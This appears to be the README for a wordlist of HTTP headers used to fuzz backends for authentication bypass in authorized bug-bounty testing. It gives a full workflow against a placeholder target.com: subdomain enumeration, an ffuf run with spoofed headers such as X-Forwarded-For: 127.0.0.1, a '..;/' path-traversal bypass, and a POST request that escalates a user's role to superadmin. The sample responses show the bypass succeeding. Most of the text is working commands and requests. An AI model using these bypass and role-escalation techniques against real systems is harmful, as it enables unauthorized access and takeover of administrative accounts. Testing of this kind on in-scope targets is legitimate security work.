# internal-headers.txt

Wordlist of HTTP headers backends sometimes trust for identity, routing or auth decisions. IP spoofing, internal-only flags, role injection, path override, host confusion, debug backdoors, cloud/CDN specific headers. 23 categories, ~500 entries.

The bug this targets: a proxy or gateway is supposed to strip/set these headers before the request hits an internal service. If there's some path where that doesn't happen (second ingress, exposed internal service, bad route) you just set the header yourself and the backend thinks you're already authenticated or internal.

Only use this on stuff you own, a lab, or a target that's actually in scope for a program you're authorized on.

## Workflow

### 1. find hosts worth testing

```
subfinder -d target.com -silent | httpx -silent -sc -title -ip > live_hosts.txt
grep -iE 'internal|admin|gateway|api|stage|dev|ops|mgmt' live_hosts.txt
```

```
https://api-internal.target.com [200] [Internal API] [10.x.x.x]
https://gateway.target.com [401] [Unauthorized]
https://admin-eu.target.com [403] [Forbidden]
```

401/403 on something you hit directly (not through the main app) is what you want - means auth is actually enforced there.

### 2. baseline it

```
GET /api/v1/admin/users HTTP/1.1
Host: admin-eu.target.com
```

```
HTTP/1.1 401 Unauthorized
{"error":"missing or invalid credentials"}
```

### 3. fuzz with ffuf

```
ffuf -u https://admin-eu.target.com/api/v1/admin/users \
     -H "FUZZ" \
     -w internal-headers.txt \
     -fc 401 \
     -mc all -v
```

`-H "FUZZ"` throws each line in as a raw header. `-fc 401` filters out anything matching the baseline so only the interesting stuff prints.

```
[Status: 200, Size: 4821, Words: 310, Lines: 1, Duration: 112ms]
    * FUZZ: X-Forwarded-For: 127.0.0.1

[Status: 200, Size: 4821, Words: 310, Lines: 1, Duration: 98ms]
    * FUZZ: X-Real-IP: 127.0.0.1

:: Progress: [505/505] :: Job [1/1] :: 134 req/sec :: Duration: [0:00:04] :: Errors: 0 ::
```

Two headers broke the baseline, both IP spoofing. Backend is treating 127.0.0.1 as "came from our own gateway."

### 4. confirm manually

```
GET /api/v1/admin/users HTTP/1.1
Host: admin-eu.target.com
X-Forwarded-For: 127.0.0.1
```

```
HTTP/1.1 200 OK
{"users":[{"id":1,"email":"root@target.com","role":"superadmin"}]}
```

### 5. also try path tricks alongside headers

```
curl -s -o /dev/null -w "%{http_code}\n" https://admin-eu.target.com/api/v1/admin/users
curl -s -o /dev/null -w "%{http_code}\n" https://admin-eu.target.com//api/v1/admin/users
curl -s -o /dev/null -w "%{http_code}\n" https://admin-eu.target.com/api/v1/admin/users/..;/
curl -s -o /dev/null -w "%{http_code}\n" -H "X-Forwarded-Host: 127.0.0.1" https://admin-eu.target.com/api/v1/admin/users
```

```
401
401
200
401
```

The `..;/` one also got through here.

### 6. prove impact before reporting

Read-only 200 is a weak report by itself. Try a write too:

```
POST /api/v1/admin/users/1/role HTTP/1.1
Host: admin-eu.target.com
X-Forwarded-For: 127.0.0.1
Content-Type: application/json

{"role":"superadmin"}
```

If that goes through, you've got privilege escalation, not just an info leak, and it pays a lot more.

## notes

- one `Header: value` per line, works directly as an ffuf wordlist or a Burp Intruder payload list (position = header)
- a lot of these only matter as a header *name* - test a few values per name (true, 1, 127.0.0.1, admin) instead of just the one in the file
- test one header at a time against baseline first, chain them later once you know which one actually did something
- categories 1-3 and 14 (IP spoofing, internal flags, role injection, gateway internals) get hits way more often than the rest. 20-23 are long shots, keep them for completeness
- check the target's actual stack first (Server header, cert SANs) and go straight for the matching cloud section instead of throwing everything at once
- confirm scope before testing, fuzzing headers against something out of scope breaks most program rules on its own
